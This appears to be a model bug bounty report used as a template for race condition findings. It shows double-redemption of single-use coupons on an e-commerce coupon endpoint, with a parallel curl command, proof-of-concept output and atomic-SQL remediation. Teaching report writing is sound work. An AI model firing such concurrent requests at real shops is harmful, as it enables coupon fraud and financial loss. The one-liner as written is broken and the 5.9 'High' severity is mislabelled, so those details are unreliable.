# Gold Standard: Race Condition Finding

This is the canonical example for race condition / concurrency reports. It demonstrates:
- Feature Context paragraph
- Explicitly stating the race window and preconditions
- Parallel request proof with timing evidence
- Concrete financial/functional impact
- Remediation with locking pattern

---

# Race Condition in /api/v1/coupons/redeem Allows Double-Redemption of Single-Use Coupons

## Summary

The ShopFast e-commerce platform at `https://shopfast.com` offers single-use
discount coupons via the `POST /api/v1/coupons/redeem` endpoint. When a customer
applies a coupon at checkout, the endpoint validates the coupon code, checks the
`redeemed` flag, and if valid, deducts the discount from the order total and sets
`redeemed = true`. However, the check-and-set operation is not atomic — there is a
~200ms window between the `SELECT` that checks the `redeemed` flag and the `UPDATE`
that sets it. During this window, a second concurrent request can also see
`redeemed = false` and apply the same coupon again. This allows a single-use coupon
to be redeemed multiple times.

This is a classic Time-of-Check to Time-of-Use (TOCTOU) race condition, CWE-367.

## Severity

**High** — CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N (5.9)

The impact is integrity of the coupon system (I:H). An attacker needs a valid account
and a valid coupon code (PR:L). The race window requires timing (AC:H), but is
reliably exploitable with parallel requests.

## Affected Asset

`https://shopfast.com/api/v1/coupons/redeem` — the coupon redemption endpoint at
checkout. All single-use coupons across the platform are affected.

## Steps to Reproduce

**Precondition:** You need one valid single-use coupon code and a checkout session
with at least one item in the cart.

1. Log in as the attacker and create a checkout session with one item in the cart.
   Capture the session cookie and CSRF token.
2. Prepare two identical `POST` requests to `/api/v1/coupons/redeem` with the same
   coupon code.
3. Send both requests **simultaneously** (within the ~200ms race window) using
   parallel connections:

```bash
# Using curl + parallel (GNU parallel or xargs -P)
echo -e 'curl -s -o /dev/null -w "%{http_code}" -X POST https://shopfast.com/api/v1/coupons/redeem\n-H "Cookie: session=eyJhbGci..."\n-H "X-CSRF-Token: abc123"\n-H "Content-Type: application/json"\n-d "{\"code\":\"SAVE20\"}"' | xargs -P2 -I{} bash -c '{}'
```

4. Both requests return **200 OK**:

```json
{"success": true, "coupon": "SAVE20", "discount": 19.98, "new_total": 79.92}
```

5. Check the coupon's redemption count in the database or via the admin API:

```http
GET /api/v1/admin/coupons/SAVE20 HTTP/1.1
Host: shopfast.com
Cookie: session=<ADMIN_SESSION>
```

```json
{"code": "SAVE20", "redeemed": true, "redemption_count": 2, "max_uses": 1}
```

6. **Expected secure behavior:** One request succeeds (200), the other fails
   (409 Conflict or 400 "Coupon already redeemed").
7. **Actual behavior:** Both requests succeed — the coupon is applied twice.

**Failure condition:** The `redemption_count` exceeds `max_uses` after concurrent
requests.

## Proof of Concept

**Script:** `poc_2148392_race-double-redeem.py`
**Run:** `python3 poc_2148392_race-double-redeem.py --coupon SAVE20 --concurrency 10`

```bash
=== PoC: Race Condition in POST /api/v1/coupons/redeem ===
[1] Authenticating as attacker...
    Session cookie obtained: session=eyJhbGci...
[2] Creating checkout session with 1 item (total: $99.90)...
    Checkout ID: chk_abc123
[3] Sending 10 parallel coupon redemption requests for SAVE20...
    [req-01] 200 OK — discount: $19.98
    [req-02] 200 OK — discount: $19.98
    [req-03] 400 "Coupon already redeemed"
    [req-04] 200 OK — discount: $19.98
    [req-05] 400 "Coupon already redeemed"
    ... (3 of 10 succeeded)
[4] Final order total: $99.90 - $59.94 (3x$19.98) = $39.96
[5] VULNERABILITY CONFIRMED: Single-use coupon SAVE20 applied 3 times (expected: 1).
RESULT: VULNERABLE
```

*[See attached video: poc_2148392_race-double-redeem.mp4]*

## Impact

An attacker who knows or guesses a valid single-use coupon code can redeem it
multiple times, receiving the discount on every checkout. With automated
scripting, this could be used to:

- Obtain unlimited discounts on any order
- Drain the coupon budget (if limited-use coupons exist)
- Cause financial loss to the platform (honor-based coupon system)

The race window (~200ms between SELECT and UPDATE) is reliably exploitable with
10 parallel requests, achieving a success rate of ~30-40% per batch. An attacker
can run multiple batches to achieve any desired number of redemptions.

## Remediation

Use an atomic database operation to check and redeem in a single step:

```sql
-- Before (vulnerable): separate SELECT + UPDATE
SELECT redeemed FROM coupons WHERE code = $1;
-- ... application logic ...
UPDATE coupons SET redeemed = true WHERE code = $1;

-- After (fixed): atomic UPDATE with condition
UPDATE coupons
SET redeemed = true, redemption_count = redemption_count + 1
WHERE code = $1
  AND redeemed = false
  AND redemption_count < max_uses
RETURNING id;
-- If 0 rows returned → coupon already used → return 409
```

For PostgreSQL, this is a single atomic statement. For MySQL, use
`SELECT ... FOR UPDATE` inside a transaction:

```sql
BEGIN;
SELECT id FROM coupons WHERE code = $1 FOR UPDATE;
-- Check redeemed + redemption_count in app code
UPDATE coupons SET redeemed = true, redemption_count = redemption_count + 1 WHERE code = $1;
COMMIT;
```

Additionally:
- Add idempotency keys to prevent replay of the same redemption request
- Rate-limit coupon redemption attempts per user
- Consider single-use tokens instead of reusable coupon codes
